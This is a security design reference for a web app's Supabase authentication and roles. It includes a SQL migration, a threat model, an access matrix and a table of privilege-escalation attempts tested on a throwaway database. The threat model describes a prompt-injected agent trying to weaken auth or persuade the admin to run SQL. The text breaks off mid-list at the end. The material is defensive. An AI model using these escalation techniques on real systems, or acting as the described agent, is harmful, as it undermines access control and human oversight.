# 7. Authentication and roles: security reference

This is the security reference for sign-in, sessions and roles in FoodAI. It covers Supabase Auth (D7), roles in `public.profiles` (D8), the checks every protected function makes (D9), how the first `super_admin` is created (D10) and the signed-in requirement for recipes (D11). See [decisions.md](decisions.md).

* **Owner:** security-expert (Argus). Co-owner of `_lib/auth.ts` and `supabase/migrations/**`: supabase-auth-engineer (Iris). Every change to these rules needs both reviews and the lead's approval.
* **Status:** design reference, 2026-12-10. Nothing here is applied. The database part lives in the migration `supabase/migrations/20261210120000_profiles_roles.sql` (reviewed, §7.6), which **the lead applies**. No agent applies it.
* **How to read this doc:**
  * Text in *"quotes"* is copied word for word from the linked source.
  * "(paraphrase)" marks our summary of a source.
  * "(observed)" marks something we ran ourselves.
  * "FoodAI rule" is our own design choice, not a vendor statement.
  * ⚠️ marks something we haven't verified.

---

## 7.1 Sources

Read on 2026-12-10. The Supabase pages were downloaded as Markdown (the URL plus `.md`).

| Topic | Canonical URL |
|---|---|
| API keys (publishable, secret, legacy) | https://supabase.com/docs/guides/getting-started/api-keys |
| Rotate a leaked API key | https://supabase.com/docs/guides/security/rotate-leaked-api-keys |
| User management, profiles table, metadata | https://supabase.com/docs/guides/auth/managing-user-data |
| Users (identities, the user object) | https://supabase.com/docs/guides/auth/users |
| Row Level Security | https://supabase.com/docs/guides/database/postgres/row-level-security |
| Custom claims and RBAC | https://supabase.com/docs/guides/api/custom-claims-and-role-based-access-control-rbac |
| User sessions | https://supabase.com/docs/guides/auth/sessions |
| PKCE flow | https://supabase.com/docs/guides/auth/sessions/pkce-flow |
| Redirect URLs | https://supabase.com/docs/guides/auth/redirect-urls |
| JWTs | https://supabase.com/docs/guides/auth/jwts |
| JWT signing keys | https://supabase.com/docs/guides/auth/signing-keys |
| Multi-factor authentication | https://supabase.com/docs/guides/auth/auth-mfa |
| Auth rate limits | https://supabase.com/docs/guides/auth/rate-limits |
| Password sign-in | https://supabase.com/docs/guides/auth/passwords |
| Login with Google | https://supabase.com/docs/guides/auth/social-sign-in/auth-google |
| Production checklist | https://supabase.com/docs/guides/deployment/going-into-prod |
| Production security checklist | https://supabase.com/docs/guides/security/production-checklist |
| Secure configuration (index) | https://supabase.com/docs/guides/security/product-security |
| supabase-js reference (`getClaims`, `getUser`, `getSession`, `signOut`, `updateUser`, `exchangeCodeForSession`) | https://supabase.com/docs/reference/javascript |
| Google OAuth 2.0 for web server apps | https://developers.google.com/identity/protocols/oauth2/web-server |
| Google sign-in branding | https://developers.google.com/identity/branding-guidelines |
| OWASP sessions, CSRF, secrets, prompt injection | see `knowledge/security-expert/docs/` |

Related FoodAI docs: [04 Agent Console](04-agent-console.md) (jobs, proposals, approval, allow-list), [05 Testing](05-testing-and-accessibility.md) (account tests A*, key tests K*, secret tests S*), [03 Netlify](03-netlify-architecture.md) (functions, env vars, rate limits).

---

## 7.2 What we protect

| Asset | Why it matters | Who may use it |
|---|---|---|
| **The `super_admin` role** | It allows Agent Console chat, jobs and **Approve**, and Approve commits to `main` and deploys to production (D3). | Only accounts the lead promotes by hand (D10) |
| User accounts (email, password, Google identity) | Account takeover. If the account is a super_admin, it is a takeover of the console too | The account owner |
| `public.profiles.role` | It is the single source of truth for roles (D8) | Read: the row's own user. Write: only the `postgres` owner, in the Dashboard |
| Claude spend (`ANTHROPIC_API_KEY`) | Cost runaway | super_admin, through the functions only |
| `GITHUB_TOKEN` (D5) | It writes to `main` | The approve function only |
| Recipe proxy capacity (TheMealDB key, Netlify quota) | Cost and quota abuse | Any signed-in user (D11) |

---

## 7.3 Threat model

### 7.3.1 Attackers

| ID | Attacker | Has | Wants |
|---|---|---|---|
| A1 | Anonymous visitor | The public site, the publishable key (it is public by design), the Supabase URL | Recipe data without an account, free use of the proxy, a way into the console |
| A2 | Signed-in `user` | A valid access token for their **own** account, the Data API (PostgREST) through the publishable key, `updateUser()` | To become `super_admin`, or to use console functions anyway |
| A3 | Script running on our origin (XSS, a malicious dependency, or agent-written JS that was approved) | Everything in `localStorage` for our origin, including the supabase-js session (access **and** refresh token) | To steal a super_admin session, or to act as that admin (chat, approve) |
| A4 | Someone controlling another URL that could receive auth redirects (a Deploy Preview, a fork PR preview, a look-alike domain) | Their own page's JS | Auth codes or tokens from email links or OAuth redirects |
| A5 | Someone holding a leaked credential | A Supabase secret / legacy `service_role` key, the legacy JWT secret, the Google client secret, or the lead's Supabase/GitHub/Google login | Direct database or Auth admin access |
| A6 | A prompt-injected or misbehaving agent | `propose_change` on allow-listed paths, plus chat text shown to the admin | To weaken auth (UI, library, functions, SQL), or to talk the admin into running SQL |

### 7.3.2 Threats and controls

| # | Threat | Main controls | What is left (residual risk) |
|---|---|---|---|
| T1 | A2 changes their own role in `profiles` through the Data API | No write grants, no write policies, guard trigger (§7.6, §7.8.2) | None found (observed, §7.6.3) |
| T2 | A2 sets `role` in `signUp` `options.data` or `updateUser({ data })` | The signup trigger hardcodes `'user'`. Nothing reads `user_metadata`/`app_metadata` for authorization (R3) | None, as long as R3 holds. The checker in `knowledge/security-expert/examples/01-role-escalation-checklist.mjs` enforces it for migrations |
| T3 | A2 forges or edits a JWT (`role`, custom claims, `alg` tricks) | Signature checked by the Auth server (`getUser`) or JWKS (`getClaims`) with asymmetric keys. The role comes from the database, never from claims (R4) | Reduced to signing-key theft (A5). Supabase holds the private key |
| T4 | A1/A2 calls console functions directly | Each function checks the token and then the role, every request (D9). It returns 404 outside production | None for direct calls |
| T5 | A3 steals the super_admin session from `localStorage` (supabase-js default storage) | Strict CSP, no `innerHTML` with data, vendored and pinned supabase-js, the deny list covers auth/console/vendor code, human diff review | **Open (§7.13 F5).** Any same-origin script can read the token. Agent-writable `public/**` JS runs on the same origin. A stolen refresh token lasts until sign-out or a password change |
| T6 | A4 hijacks a password-reset or confirmation link through a wildcard redirect URL | Exact redirect URLs only, no `*.netlify.app` wildcard. PKCE: the code is single-use and valid for 5 minutes | `http://localhost:8888/**` (dev) stays on the list. Remove it when a separate dev project exists (§7.9.1) |
| T7 | A5 uses a leaked secret / `service_role` key | FoodAI creates none (D9). Legacy keys are disabled. `profiles` grants nothing to `service_role`, and the guard blocks `service_role` on insert and update (observed, §7.6.3 T10, T16, T17). Scans K1–K4 | A secret key could still use the Auth admin API, for example to generate a sign-in link for the lead's email. **So no secret key may exist** (§7.10) |
| T8 | A5 takes over the lead's Supabase, GitHub or Google account | MFA on all three (§7.9.4) | Account recovery paths of those providers |
| T9 | A6 proposes changes to auth UI, the auth library, functions, migrations or headers | Server-side deny list in `propose_change` **and** at approve (§7.11.2), plus human review | Closed 2026-12-12 (Argus re-review): `_headers`/`_redirects` (any directory), the manifest, the shared `public/js/ui.js`, `public/js/app-shell.js` and `public/css/**` that auth and console pages load, and any `.js`/`.mjs`/`.cjs` file directly in `public/` (a root-level script could be registered as a service worker for scope `/` and replace `/sw.js`) are denied, case-insensitively. Still open under F5: other agent-writable same-origin JS can write Cache Storage, which `/sw.js` serves cache-first to the auth and console pages (flagged next to the diff, not blocked); the icons those pages show stay writable (SVG in `<img>`, no script) |
| T10 | A6 asks the admin in chat to "just run this SQL" | FoodAI rule: role SQL is typed only from §7.8 of this doc, never copied from agent output | Depends on people |
| T11 | A1 brute-forces sign-in or floods sign-up | Supabase Auth rate limits (§7.9.1), email confirmation, generic error messages | The defaults are per IP and fairly generous. CAPTCHA is a follow-up ⚠️ |
| T12 | A1 uses anonymous sign-in to get an `authenticated` token | Anonymous sign-ins stay **off**. The server rejects `is_anonymous: true` (R6) | None, if both hold |

Source notes:
* T5: supabase-js keeps the session in browser storage, and the docs say HTTP-only cookies are *"not feasible"* for apps with client-side JavaScript (paraphrase of [sessions](https://supabase.com/docs/guides/auth/sessions), "Using HTTP-only cookies").
* T7: a secret key *"bypasses Row Level Security, so it must never leave your control"* ([api-keys](https://supabase.com/docs/guides/getting-started/api-keys)).
* T12: an anonymous user *"assumes the `authenticated` role"* ([RLS](https://supabase.com/docs/guides/database/postgres/row-level-security)).

---

## 7.4 Rules, most important first

1. **R1. Roles live only in `public.profiles.role`** (D8). No other store counts: not JWT claims, `user_metadata`, `app_metadata`, `localStorage`, Blobs or a request header or body.
2. **R2. No app path can grant a role.** No write grant, no write policy, no RPC, no Edge Function, no function code and no secret key. The only path is the lead running SQL in the Supabase Dashboard (D10).
3. **R3. Never authorize from metadata.** The docs say: *"Users can edit their own user metadata, so a role or tenant ID stored there lets a user grant themselves access."* and *"Don't use user metadata, including the `user_metadata` claim in the JWT, in RLS policies or authorization logic."* ([managing-user-data](https://supabase.com/docs/guides/auth/managing-user-data)). FoodAI doesn't use `app_metadata` for roles either, because setting it needs a secret key.
4. **R4. Every protected function verifies the token and then reads the role from the database, on every request** (D9). The role is never cached across requests. Order and status codes are in §7.7.
5. **R5. Publishable key only.** `SUPABASE_URL` and `SUPABASE_PUBLISHABLE_KEY` are the only Supabase values FoodAI stores. No `sb_secret_…` or `service_role` key is created for FoodAI, stored by it or used by it, including in tests (§7.10).
6. **R6. Only real, confirmed users get through.** Confirm email is on. Anonymous sign-ins are off. The server rejects tokens whose `role` claim isn't `authenticated` and tokens with `is_anonymous: true`.
7. **R7. Exact redirect URLs.** No wildcard covering `netlify.app` or Deploy Previews. Use `flowType: 'pkce'`.
8. **R8. Console functions return 404 outside the production deploy context**, before any other check.
9. **R9. State-changing console requests also pass the Origin / `Sec-Fetch-Site` / `X-Requested-With` guard** (defence in depth; see `knowledge/security-expert/examples/02-csrf-origin-guard.mjs`).
10. **R10. Tokens are never logged, stored in Blobs or echoed.** Log the user id (UUID), not the email or the token. Errors are generic codes.
11. **R11. The browser is UX only.** Hiding the Agents page from non-admins is cosmetic. The functions are the gate.
12. **R12. Agents can't touch auth.** The deny list covers `supabase/**`, `public/auth/**`, `public/js/auth/**`, `public/console/**`, `public/js/console/**` and `public/vendor/**`, plus any `.js`/`.mjs`/`.cjs` file directly in `public/` (a root-scope service worker could take over the auth pages) and the existing entries (§7.11.2).
13. **R13. Humans with MFA guard the keys.** The lead's Supabase, GitHub and Google accounts use MFA. Requiring MFA (`aal2`) for super_admin in the app is a follow-up ⚠️ (§7.13 F13).

---

## 7.5 Access matrix

D9 and D11. "401" = no valid token. "403" = valid token, wrong role or no profile row. "404" = function hidden outside production.

| Route | Method | Anonymous | `user` | `super_admin` | Server check |
|---|---|---|---|---|---|
| Static pages: `/`, `/recipe*`, `/auth/*`, `/console/` (files only) | GET | page loads | page loads | page loads | none (pages are public; data isn't) |
| `/api/config` → `{ supabaseUrl, supabasePublishableKey }` | GET | 200 | 200 | 200 | none. Values come from env, never from `public/` |
| `/api/meals/*` | GET | **401** | 200 | 200 | `requireUser` (may use `getClaims`, §7.7) |
| `/api/agents` | GET | **401** | **403** | 200 | 404 outside prod → `requireRole('super_admin')` (`getUser`; `getClaims` under proposed P1) |
| `/api/agents/:name/chat` | POST | **401** | **403** | 200 | as above + Origin guard + Netlify rule `agent-chat` 10/60 s + Blobs caps |
| `/api/jobs` | POST | **401** | **403** | 202/200 | as above + Origin guard + Blobs caps |
| `/api/jobs/:id` | GET | **401** | **403** | 200 | as above |
| `/api/proposals/:id` | GET | **401** | **403** | 200 | as above |
| `/api/proposals/:id/approve` | POST | **401** | **403** | 200 | as above + Origin guard. **The role is re-checked on this request**; nothing is trusted from when the job was created |
| `/api/proposals/:id/reject` | POST | **401** | **403** | 200 | as above + Origin guard |
| `/api/internal/jobs-run` | POST (background) | n/a | n/a | n/a | `x-job-secret` = `JOB_INVOKE_SECRET` (timing-safe). No user token goes in; the creator's user id is stored on the job |
| Supabase Data API `public.profiles` | GET | 401/permission error | own row only | own row only | grants + RLS (§7.6) |
| Supabase Data API `public.profiles` | POST/PATCH/DELETE | denied | denied | denied | no grants (§7.6) |
| `/api/auth/login`, `/api/auth/logout` | — | removed | removed | removed | replaced by Supabase Auth (D7) |

FoodAI rule: don't pass user access tokens to `jobs-run` or store them in Blobs (R10). The dangerous action, Approve, re-checks the role with the approver's own token.

---

## 7.6 Database: the profiles migration

> **Source of truth: [`supabase/migrations/20261210120000_profiles_roles.sql`](../supabase/migrations/20261210120000_profiles_roles.sql)** (owner Iris, reviewed by Argus on 2026-12-10). Its header has the sources, how to apply it, the verification queries and the D10 bootstrap. **The lead applies it** (Dashboard SQL Editor or `supabase db push --remote`). Not applied yet. Agents can't write `supabase/**` (deny list), and no agent applies migrations.
>
> The block below is a **copy of the migration's SQL** with shorter comments, so this doc can be read on its own. If they ever differ, the migration wins. Two checks keep them equal: `knowledge/security-expert/examples/01-role-escalation-checklist.mjs` fails if this block and the migration differ in any statement (comments and whitespace ignored), and `knowledge/supabase-auth-engineer/examples/01-check-rls.sh` fails if Iris's knowledge copy `01-profiles-rls.sql` differs from the migration. Change the migration first, then this block. The review deltas **[Δ1]** and **[Δ2]** (§7.6.2) are in the migration.

<!-- reference-sql:start -->
```sql
-- Copy of supabase/migrations/20261210120000_profiles_roles.sql (comments shortened). The migration wins.
begin;

-- Creating the foreign key and the trigger locks auth.users briefly. Give up after 10 s instead of
-- queueing sign-ups behind us; the transaction rolls back and the lead runs it again.
set local lock_timeout = '10s';

-- 0. Pre-flight: refuse to run on a non-Supabase database or a second time (raise => full rollback).
do $preflight$
begin
  if to_regclass('auth.users') is null then
    raise exception 'FoodAI profiles migration: auth.users not found. Nothing was changed.'
      using hint = 'Run this only in the Supabase Dashboard SQL Editor of the FoodAI project (or with supabase db push).';
  end if;
  if to_regclass('public.profiles') is not null then
    raise exception 'FoodAI profiles migration already applied: public.profiles exists. Nothing was changed.'
      using hint = 'Do not run 20261210120000_profiles_roles.sql twice. Use the verification queries in its header.';
  end if;
  if to_regprocedure('public.handle_new_user()') is not null
     or to_regprocedure('public.profiles_guard_role()') is not null
     or exists (select 1 from pg_catalog.pg_trigger
                 where tgrelid = 'auth.users'::regclass and tgname = 'on_auth_user_created') then
    raise exception 'FoodAI profiles migration: public.handle_new_user(), public.profiles_guard_role() or trigger on_auth_user_created already exists. Nothing was changed.'
      using hint = 'Something (for example a Supabase starter template) created them. Review and remove them by hand with security-expert, then run this file.';
  end if;
end
$preflight$;

-- 1. The profiles table (D8). One row per auth user; role defaults to 'user'.
create table public.profiles (
  id              uuid primary key references auth.users (id) on delete cascade,
  role            text not null default 'user' check (role in ('user', 'super_admin')),
  created_at      timestamptz not null default now(),
  role_updated_at timestamptz
);
comment on table public.profiles is
  'FoodAI app roles (D8). Written only by the signup trigger and by the lead in the SQL Editor (D10).';

-- 2. Take back the default grants. Revoke ALL, not only insert/update/delete: the defaults also
--    include TRUNCATE (RLS does not apply to it), REFERENCES, TRIGGER, and SELECT for anon.
--    [Δ1] service_role too: grants still apply to it, so a leaked secret key can't write roles.
revoke all on table public.profiles from anon, authenticated, service_role;
grant select on table public.profiles to authenticated;

-- 3. RLS with exactly ONE policy: a signed-in user reads only their own row.
alter table public.profiles enable row level security;

create policy "profiles: read own row"
  on public.profiles for select
  to authenticated
  using ( (select auth.uid()) = id );

-- 4. Role guard (defence in depth). SECURITY INVOKER on purpose: inside a security definer
--    function current_user is the owner, and the check would never fire.
--    [Δ2] Also runs on INSERT, so delete-then-insert can't create a super_admin row.
create function public.profiles_guard_role()
returns trigger
language plpgsql
security invoker
set search_path = ''
as $$
begin
  if tg_op = 'INSERT' then
    if new.role is distinct from 'user' and current_user in ('anon', 'authenticated', 'service_role') then
      raise exception 'role changes are only allowed from the Supabase Dashboard SQL editor'
        using errcode = '42501';
    end if;
    return new;
  end if;
  if new.id is distinct from old.id then
    raise exception 'profiles.id cannot change' using errcode = '42501';
  end if;
  if new.role is distinct from old.role then
    if current_user in ('anon', 'authenticated', 'service_role') then
      raise exception 'role changes are only allowed from the Supabase Dashboard SQL editor'
        using errcode = '42501';
    end if;
    new.role_updated_at := now();
  end if;
  return new;
end;
$$;
revoke execute on function public.profiles_guard_role() from public, anon, authenticated, service_role;

create trigger profiles_guard_role
  before insert or update on public.profiles
  for each row execute function public.profiles_guard_role();

-- 5. Signup trigger: always role 'user'. Never reads raw_user_meta_data / raw_app_meta_data.
create function public.handle_new_user()
returns trigger
language plpgsql
security definer
set search_path = ''
as $$
begin
  insert into public.profiles (id, role) values (new.id, 'user');
  return new;
end;
$$;
revoke execute on function public.handle_new_user() from public, anon, authenticated, service_role;

create trigger on_auth_user_created
  after insert on auth.users
  for each row execute function public.handle_new_user();

-- 6. Backfill: users who signed up before this migration get a 'user' profile too.
insert into public.profiles (id, role)
select u.id, 'user' from auth.users u
on conflict (id) do nothing;

commit;
```
<!-- reference-sql:end -->

### 7.6.1 Why each part is there

| Part | Reason | Source |
|---|---|---|
| One `begin … commit` transaction | Either everything is created or nothing is. A table without its guard or its policy can never exist, even for a moment (observed: a failed second run leaves `pg_dump` identical) | FoodAI rule |
| `set local lock_timeout = '10s'` | The foreign key and the trigger take a short lock on `auth.users`, which blocks sign-ups (and sign-ins that update the row) while the transaction runs. If the lock isn't free in 10 s, the script rolls back instead of piling up Auth requests. `set local` ends with the transaction | FoodAI rule ([PostgreSQL `lock_timeout`](https://www.postgresql.org/docs/current/runtime-config-client.html)) |
| Pre-flight `do` block | Stops with a readable message, and rolls everything back, if `auth.users` is missing (wrong database) or if `profiles`, either function or the `on_auth_user_created` trigger already exists (second run, or a starter template). There are deliberately no `drop … if exists` statements, so a re-run can't drop and re-create the guard or the policy | FoodAI rule (observed in `01-check-rls.sh`) |
| `enable row level security` | *"A table in an exposed schema without RLS is readable and writable by any role with a grant on it."* | [RLS](https://supabase.com/docs/guides/database/postgres/row-level-security) |
| `revoke all … from anon, authenticated` | *"Adding policies doesn't take those grants back."* The default grants include `select`, `insert`, `update`, `delete`, `truncate`, `references`, `trigger` (and `maintain` on PG17). RLS doesn't apply to `TRUNCATE`, and `anon` would keep `SELECT`. A table-level revoke also removes column grants, and none exist on a new table | RLS, "Grants and policies" |
| Only a `select` grant and policy | Without an update policy, RLS blocks updates. Without an update **grant**, the update fails earlier with `42501` (*"A missing grant raises a `42501` error before any policy runs"*) | RLS |
| [Δ1] `revoke all … from service_role` (FoodAI rule) | `service_role` bypasses RLS but **not grants** (*"A missing grant returns a permission error, including for `service_role`"*). So even a leaked secret key can't read or change a role through the Data API (observed, T10) | [api-keys](https://supabase.com/docs/guides/getting-started/api-keys) |
| Guard is `security invoker` | Inside a `security definer` function `current_user` is the owner, so the check would always pass. We tested that variant and it failed open (observed, W1) | §7.6.3 |
| Guard blocks `anon`, `authenticated` **and `service_role`** | Covers every role the Data API (PostgREST, and pg_graphql through it) switches to. An allow-list (`current_user <> 'postgres'`) would be stricter. It's optional because it depends on the role the SQL Editor uses (⚠️) | FoodAI rule |
| [Δ2] Guard also runs **before insert**, with `is distinct from 'user'` | With table grants, `service_role` could delete a row and insert it again as `super_admin`, and an update-only guard never fires (observed T16 on the earlier tested migration). `is distinct from` also treats a `null` role as a change | FoodAI rule |
| Guard blocks `id` changes, for everyone | The row can't be moved to another user, not even by the owner (observed, T18) | FoodAI rule |
| Guard stamps `role_updated_at` | Every role change leaves a timestamp, even if the person running the SQL forgets to set it (D10 audit). It is "last change", not an audit log | FoodAI rule |
| `revoke execute` on both trigger functions | *"A `security definer` function in an exposed schema is callable over the Data API with the creator's privileges."* Both functions live in **`public`** (exposed), so execute is revoked from `public`, `anon`, `authenticated` and `service_role` (observed T8). FoodAI doesn't create a `private` schema; moving the functions to an unexposed schema would be optional extra hardening, not part of this migration. Trigger firing doesn't need the caller's execute right (observed T1, T17) | RLS, "Use security definer functions" |
| Signup trigger `security definer set search_path = ''` | Matches the docs' pattern; the trigger writes as the owner because the table has no insert grant. Every name inside is schema-qualified. The docs warn *"If the trigger fails, it could block signups, so test your code thoroughly."* | [managing-user-data](https://supabase.com/docs/guides/auth/managing-user-data) |
| The signup trigger ignores metadata | The docs' example copies `raw_user_meta_data` into the profile. We don't, because users control that field (R3). Odd or huge metadata can't make the insert fail and block sign-up (observed) | managing-user-data |
| `execute function` (not `execute procedure`) | Current PostgreSQL syntax; `procedure` is the older spelling of the same thing | [PostgreSQL `CREATE TRIGGER`](https://www.postgresql.org/docs/current/sql-createtrigger.html) |
| Backfill `insert … select … on conflict do nothing` | Users who signed up before the migration get a `'user'` row, so `requireRole` returns 403 instead of failing on a missing row. It runs as the owner (RLS doesn't apply), inserts the literal `'user'` and reads no metadata. The `auth.users` lock taken in step 1 waits for in-flight sign-ups and blocks new ones until `commit`, and each statement sees all committed rows, so nobody is missed | FoodAI rule (observed backfill of a user whose metadata claimed `super_admin`) |
| `check (role in (...))` | Typos such as `'admin'` fail instead of creating a role nothing understands | FoodAI rule |

### 7.6.2 Review findings

**On D8's wording and the earlier tested migration (2026-12-10, resolved in the migration):**

| Sev | Finding | Status |
|---|---|---|
| should fix | D8 says `revoke insert, update, delete … from anon, authenticated`. That leaves `TRUNCATE` (RLS doesn't apply to it), `REFERENCES`, `TRIGGER`, and `SELECT` for `anon`. A signed-in role could truncate `profiles`, which wipes every role including the admin's (observed W2). PostgREST doesn't expose `TRUNCATE` ⚠️, so this is defence in depth, but it costs nothing | Fixed: `revoke all`, then `grant select` |
| should fix | D8 doesn't say how the guard runs. As `security definer` it fails open (observed W1) | Fixed: `security invoker`; checker rule `GUARD_NOT_DEFINER` |
| should fix | **[Δ1]** The earlier tested migration left `service_role` grants on `profiles`. **[Δ2]** Its guard was `before update` only. Together they let a leaked secret key delete a profile and re-insert it as `super_admin` (observed T16). Low likelihood (D9: no secret key exists), high impact | Fixed: `service_role` in `revoke all`; guard `before insert or update` with an insert branch; execute on the guard revoked. Checker rules `REVOKE_SERVICE_ROLE`, `SERVICE_ROLE_INSERT_PATH` |

The lead should confirm [Δ1] and [Δ2] as refinements of D8 (the D8 row still says `before update` and revokes from `anon, authenticated` only). They only remove privileges.

**Review of `20261210120000_profiles_roles.sql` (Argus, 2026-12-10): approved with notes.** No blocking or should-fix findings. The checker and Iris's PostgreSQL 16 suite both pass, plus the extra attacks T19–T22 below.

| Sev | Finding | Recommendation |
|---|---|---|
| note | **The guard can't see through a `security definer` function.** Inside one, `current_user` is its owner (`postgres`), so a future "helper" RPC that writes `profiles` would let any caller change roles (observed W3). Nothing like it exists today. The signup trigger is the only definer function and it inserts the literal `'user'` | New checker rule `DEFINER_WRITES_PROFILES` (blocking). Review rule: no `security definer` function other than `handle_new_user` may write `profiles`. ⚠️ Optional hardening for Iris to evaluate: also refuse role changes when `session_user = 'authenticator'` (the PostgREST login role), which a definer function can't hide. Not verified on a Supabase stack |
| note | The guard is a deny-list (`anon`, `authenticated`, `service_role`). Any other role with write access (for example a future Supabase-internal role) isn't blocked by the trigger, only by having no grant | Acceptable: those roles hold no grants on `profiles`. ⚠️ Not verified which roles the Supabase SQL Editor and pg-meta use; the bootstrap checks `select current_user` first |
| note | If the SQL Editor runs as a role other than `postgres`, that role owns the table and functions. Nothing opens up (client grants are revoked by owner, the guard still blocks the client roles), but the lead's later `update` as `postgres` could then fail for lack of a grant | Fail closed. Bootstrap step `select current_user` already says stop if it isn't `postgres` |
| note | ⚠️ How `supabase db push` treats the explicit `begin`/`commit` isn't verified (the CLI may wrap each migration in its own transaction) | Try `supabase db reset` on a local stack before the first push (already in the migration header) |
| note | ⚠️ pg_graphql (E8) is not tested. It runs as the caller's role, so grants, RLS and the guard should apply | Disable the GraphQL extension if unused (§7.9.1) |
| note | The DB suite checks table-level privileges (`has_table_privilege`), not column-level ones. A later `grant update (role) …` would not show up there (the guard still blocks it, T21) | Iris: add a `has_any_column_privilege` check for `INSERT`/`UPDATE`/`REFERENCES` in `01-check-rls.sql` and the pgTAP port |

### 7.6.3 Attack tests (observed)

We ran these on a throwaway **vanilla PostgreSQL 16.15** with `supabase/migrations/20261210120000_profiles_roles.sql` applied (`MIGRATION=… bash knowledge/supabase-auth-engineer/examples/01-check-rls.sh`, plus T19–T22 and W3 run ad hoc by Argus on 2026-12-10). Small stand-ins played the parts of Supabase (`00-auth-stub.sql`): roles `anon`, `authenticated`, `service_role` (`BYPASSRLS`) and `supabase_auth_admin`; an `auth.users` table; `auth.uid()` reading `request.jwt.claim.sub`; and Supabase-style default grants on tables and functions. ⚠️ This is **not** a Supabase stack. Re-run the same cases as pgTAP tests under `supabase start` (`supabase/tests/`; owner Iris, tests Quinn) before applying the migration in production.

| ID | Attempt (as) | Expected | Result |
|---|---|---|---|
| T0 | A user who signed up **before** the migration, with `{"role":"super_admin"}` in both metadata fields; then a second run of the migration | backfilled as `user`; second run aborts and changes nothing | `user` ✔; readable pre-flight error, `pg_dump` unchanged ✔ |
| T1 | Sign up through `auth.users` with `{"role":"super_admin"}` in user **and** app metadata, plus odd and 100 KB metadata (`supabase_auth_admin`) | profile `role = user`, sign-up not blocked | `user` ✔ |
| T2 | Read own row (`authenticated`) | 1 row | 1 row ✔ |
| T3 | Read the lead's row by id | 0 rows | 0 ✔ |
| T4 | `update profiles set role='super_admin'` on own row | denied | `permission denied for table profiles` ✔ |
| T5 | `insert` a new profile with `super_admin`, and an upsert `on conflict do update` | denied | `permission denied` ✔ (both) |
| T6 | `delete` own row (to re-insert it later) | denied | `permission denied` ✔ |
| T7 | `truncate profiles` | denied | `permission denied` ✔ |
| T8 | Call `public.profiles_guard_role()` / `public.handle_new_user()` directly | denied | `permission denied` / trigger-only ✔ |
| T9 | `select` as `anon` | denied | `permission denied` ✔ |
| T10 | `update … role` and `select` as `service_role` (a leaked secret key) | denied | `permission denied` ✔ |
| T11 | A later migration wrongly grants `insert`/`update`/`delete` and adds own-row write policies, then self-promotion and delete-then-insert as `super_admin` are tried (`authenticated`) | guard raises | `role changes are only allowed from the Supabase Dashboard SQL editor` ✔ (both) |
| T12 | D10 promotion as `postgres` | `UPDATE 1`, stamped | ✔ (`current_user` = `postgres`) |
| T13 | Promotion as `postgres` without setting `role_updated_at` | auto-stamped | ✔ |
| T14 | `role = 'admin'` | check violation | ✔ |
| T15 | Delete the auth user (`supabase_auth_admin`) | profile cascades away | ✔ |
| T16 | `service_role` with its default grants given back: delete a profile, re-insert as `super_admin` | guard raises | `role changes are only allowed…` ✔ ([Δ2]; on the earlier migration this **succeeded** ✘) |
| T17 | Same, then `update … role = 'super_admin'` | guard raises | ✔ |
| T18 | Move a profile to another existing auth user's id (as `postgres`) | guard raises | `profiles.id cannot change` ✔ |
| T19 | `service_role` with mistaken grants: `insert … role 'user' … on conflict (id) do update set role = 'super_admin'` | guard raises | ✔ (the update branch fires) |
| T20 | `service_role` with mistaken grants: `merge into profiles … when matched then update set role = 'super_admin'` | guard raises | ✔ |
| T21 | Mistaken **column** grant `grant update (role) … to authenticated` plus a `using (true)` update policy, then self-promotion | guard raises | ✔ |
| T22 | `authenticated`: `alter table profiles disable trigger …`; `set session_replication_role = replica` (which would skip triggers) | denied | `must be owner` ✔; `permission denied to set parameter` ✔ |
| W1 | **Counterfactual:** guard as `security definer` plus a mistaken update grant | (shows the risk) | self-promotion **succeeded** ✘ |
| W2 | **Counterfactual:** D8-literal revoke list, `truncate` as `authenticated` | (shows the risk) | table **emptied** ✘ |
| W3 | **Counterfactual:** a `security definer` function owned by `postgres` that updates `profiles.role`, with execute granted to `authenticated` | (shows the risk) | promotion **succeeded** ✘ (`current_user` inside = `postgres`). Caught by checker rule `DEFINER_WRITES_PROFILES` |

The signup trigger fired for `supabase_auth_admin` with execute revoked from client roles (observed, T1). ⚠️ Confirm under `supabase start` that sign-up still works, because Supabase's real role setup differs from our stand-ins.

---

## 7.7 Token verification rules (Netlify Functions)

### 7.7.1 Which call to use

| Call | What it does (source) | FoodAI use |
|---|---|---|
| `auth.getUser(jwt)` | *"performs a network request to the Supabase Auth server, so the returned value is authentic and can be used to base authorization rules on."* *"Should always be used when checking for user authorization on the server."* | Console functions (`requireRole`). Under proposed P1, only the state-changing ones. **Rate limit:** `/auth/v1/user` is in Supabase's per-IP bucket, *"30 requests per 5 minutes, with bursts up to 30 requests"* ([rate-limits](https://supabase.com/docs/guides/auth/rate-limits)). All function calls leave from Netlify's IPs, so they share it. P1 and the phase 0 spike in doc 06 handle this. Don't add more `getUser` calls without checking P1 |
| `auth.getClaims()` | Verifies the JWT against the project's JWKS. *"If your project is using asymmetric JWT signing keys, then the verification is done locally usually without a network request"*. With a symmetric secret, *"it always sends a request similar to `getUser()`"* Allowed for `/api/meals/*` (`requireUser`) because of volume. **Proposed P1** ([decisions.md](decisions.md), not yet accepted) also allows it for the console **GETs** (`/api/agents`, `/api/jobs/:id`, `/api/proposals/:id`), and keeps `getUser` on the state-changing console calls (chat, jobs, approve, reject). The role read stays on every request. Requires asymmetric signing keys. ⚠️ The downloaded reference shows only the no-argument form; check that the pinned supabase-js version accepts a token argument (`getClaims(jwt)`) before relying on it |
| `auth.getSession()` | *"the user object returned by this function **must not be trusted**"* when storage is insecure; *"`getSession` is insecure on the server."* | **Never** on the server |
| `user.user_metadata`, `app_metadata`, any JWT claim other than `sub`/`role`/`is_anonymous`/`exp` | Users can edit `user_metadata` (R3). FoodAI rule: we don't authorize on `app_metadata` either | **Never** for authorization |

Source for all rows: [supabase-js reference](https://supabase.com/docs/reference/javascript) (getUser, getClaims, getSession sections).

The `role` claim in a Supabase JWT is *"The Postgres role to use when applying Row Level Security policies"* ([JWTs](https://supabase.com/docs/guides/auth/jwts)): `authenticated` or `anon`. It is **not** our app role. Never compare it with `super_admin`.

### 7.7.2 Order of checks and status codes

```
console function:                         recipe function:
1. deploy context ≠ production → 404      (no context check)
2. method not allowed → 405               1. method → 405
3. state-changing? Origin/Sec-Fetch-Site/
   X-Requested-With guard fails → 403
4. Authorization header missing, not      2. same → 401
   "Bearer <one token>", or > 4 KB → 401
5. getUser(token)* error / no user → 401  3. getClaims(token) error → 401
6. user is anonymous → 401                4. is_anonymous or role ≠ 'authenticated' → 401
